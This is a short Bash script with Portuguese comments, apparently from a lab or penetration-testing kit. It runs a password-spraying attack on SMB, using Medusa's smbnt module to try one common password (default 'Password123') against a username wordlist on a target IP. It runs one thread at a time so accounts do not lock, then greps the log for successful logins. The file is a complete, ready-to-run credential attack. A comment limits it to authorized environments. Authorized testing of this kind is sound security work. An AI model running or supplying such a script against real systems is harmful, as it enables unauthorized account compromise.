#!/usr/bin/env bash
#
# ataque_smb.sh - Password spraying em SMB com Medusa (módulo smbnt).
# USO EXCLUSIVO EM AMBIENTE AUTORIZADO / CONTROLADO.
#
# Spraying = UMA senha comum testada contra MUITOS usuários (-t 1 p/ evitar lockout).
#
# Uso: ./ataque_smb.sh <IP_ALVO> <SENHA_COMUM>
set -euo pipefail

ALVO="${1:-10.0.0.20}"
SENHA="${2:-Password123}"
BASE="$(cd "$(dirname "$0")/.." && pwd)"
mkdir -p "$BASE/logs"

echo "[*] Password spraying SMB contra $ALVO com a senha '$SENHA'..."
medusa -h "$ALVO" \
       -U "$BASE/wordlists/users.txt" \
       -p "$SENHA" \
       -M smbnt \
       -t 1 \
       -O "$BASE/logs/smb_resultado.log"

echo "[+] Concluído. Procure por [SUCCESS] em logs/smb_resultado.log"
grep -i "SUCCESS" "$BASE/logs/smb_resultado.log" || echo "    Nenhuma credencial válida encontrada."
